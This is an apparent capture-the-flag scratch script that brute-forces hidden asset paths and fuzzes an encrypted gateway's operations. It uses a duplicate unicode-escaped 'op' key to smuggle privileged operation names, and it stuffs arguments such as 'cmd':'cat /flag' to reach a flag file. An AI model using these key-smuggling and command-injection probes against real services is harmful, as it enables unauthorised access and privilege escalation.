#!/usr/bin/env python3
"""Session-3: (A) remaining asset bundle paths in /js/ and /; (B) thematic op names missed by sweeps."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

# ---- A: assets ----
NAMES = ["operator","ops","console","admin","review","incident","telemetry","oa","worker","gateway",
         "blackbox","dashboard","panel","staff","internal","runbook","playbook","triage","evidence"]
EXTS = [".js",".min.js",".html",".json"]

# ---- B: ops ----
OPS = ["runbook","playbook","retrospective","triage","bridge","warroom","war_room","preserve",
 "collect_diagnostics","support_bundle","bundle","breakglass","break_glass","break-glass",
 "emergency","emergency_access","override","override_access","unlock_operator_access","jit",
 "jit_access","temporary_access","temp_access","just_in_time","attest","attestation","enclave",
 "gatekeeper","keymaster","overseer","custodian","sentry","auditor","unseal","decrypt","clearance",
 "top_secret","classified","grant_operator_access","request_grant","the_box","whats_on_the_box",
 "read_the_box","operator_access_grant","access_grant","run_book","op_runbook","box_access",
 "boxaccess","read_box_access","get_box","getbox"]
ARGS = {"channel":"oa","role":"operator","scope":"operator","access":"oa","level":"oa","typ":"operator",
 "type":"operator","as":"operator","operator":True,"user":"operator","name":"operator","who":"operator",
 "identity":"operator","principal":"operator","grant":"operator","to":"oa","target":"oa","mode":"operator",
 "path":"/flag","file":"/flag","filename":"/flag","cmd":"cat /flag","command":"cat /flag","q":"flag",
 "metric":"flag","id":"R0000","key":"flag","node":"tele-a1","host":"tele-a1","data":"flag","text":"flag",
 "dir":"/","root":"/","pattern":"*","reason":"incident review","purpose":"incident review"}

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv),
           "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:200]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"])).decode()[:300]

def main():
    errs = 0
    print("=== A: assets ===", flush=True)
    for d in ["/js/", "/"]:
        for n in NAMES:
            for e in EXTS:
                p = d + n + e
                try:
                    st, hd, b = gw.http_get(p, timeout=6)
                except Exception as ex:
                    errs += 1; print("ERR", p, str(ex)[:40], flush=True); time.sleep(1.5)
                    if errs >= 4: print("aborting assets", flush=True); break
                    continue
                if not (st == 404 and b.strip() == b'{"error":"not found"}'):
                    print("HIT", st, p, len(b), b[:100], flush=True)
                time.sleep(0.3)
            if errs >= 4: break
        if errs >= 4: break

    print("=== B: thematic ops ===", flush=True)
    g = gw.Gateway(); g.boot()
    hits = 0
    for name in OPS:
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(ARGS) + '}').encode()
        try:
            st, body = call_raw(g, pt)
        except Exception as e:
            print("EXC", name, repr(e)[:60], flush=True); time.sleep(1.2); continue
        if not (st == 400 and "bad envelope" in body):
            hits += 1; print("HIT", name, "=>", st, body[:300], flush=True)
        time.sleep(0.45)
    print("DONE ops", len(OPS), "hits", hits, flush=True)

if __name__ == '__main__':
    main()
